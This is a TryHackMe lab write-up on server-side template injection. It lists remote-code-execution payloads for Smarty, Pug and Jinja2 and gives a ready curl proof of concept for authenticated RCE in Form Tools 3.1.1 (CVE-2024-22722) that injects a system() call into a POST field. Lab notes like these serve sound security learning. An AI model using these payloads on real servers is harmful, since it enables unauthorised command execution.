# Server-Side Template Injection (SSTI) + a real CVE

**Platform:** TryHackMe · **Vuln:** SSTI across several engines, then CVE-2024-22722

## Engine-specific RCE payloads
| Engine | Payload |
|---|---|
| Smarty (PHP) | `{system("cat filename.txt")}` |
| Pug / Jade | `spawnSync` with args as a separate array |
| Jinja2 (Python) | subclass-chain payload (`{{ ''.__class__.__mro__...__subclasses__() }}` → `Popen`) |

**Jinja2 gotcha:** output showed the filename prefixed with `b'` (Python bytes
notation) — the real filename omits that prefix.

**sstimap:** needed `pip3 install mechanize --break-system-packages`; note it
has **no `--auth`** flag.

## Real-world task — Form Tools 3.1.1 (CVE-2024-22722)
Authenticated RCE. Don't waste time on sstimap/UI guessing — go straight to the PoC:
- Endpoint: `POST /global/code/actions.php`
- Body: `action=create_new_view_group&group_name={system("COMMAND")}&form_id=X`
- Required headers: `X-Requested-With: XMLHttpRequest` + valid session cookie
```bash
curl -s "http://TARGET/global/code/actions.php" \
  -H "X-Requested-With: XMLHttpRequest" \
  -b "PHPSESSID=SESSION" \
  --data 'action=create_new_view_group&group_name={system("id")}&form_id=1'
```

## Lesson
When a known CVE exists, use the documented PoC directly rather than automated
scanners that fight the lab's intended path.

---

<div align="center">

**Author | Gresa Hisa**

</div>
